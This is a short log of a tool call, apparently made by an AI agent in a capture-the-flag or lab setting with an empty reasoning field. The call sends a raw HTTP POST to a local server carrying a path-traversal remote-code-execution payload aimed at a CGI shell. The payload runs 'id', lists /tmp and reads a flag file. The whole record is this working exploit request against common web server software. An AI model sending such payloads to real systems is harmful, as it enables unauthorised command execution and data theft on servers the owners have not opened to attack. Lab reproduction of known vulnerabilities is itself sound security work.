# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"packet":"POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32940\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 65\r\nConnection: close\r\n\r\necho Content-Type: text/plain; echo; id; ls -la /tmp; cat /tmp/flag","save-packet":true,"timeout":10},"identifier":"reproduce_rce_packet"}
```

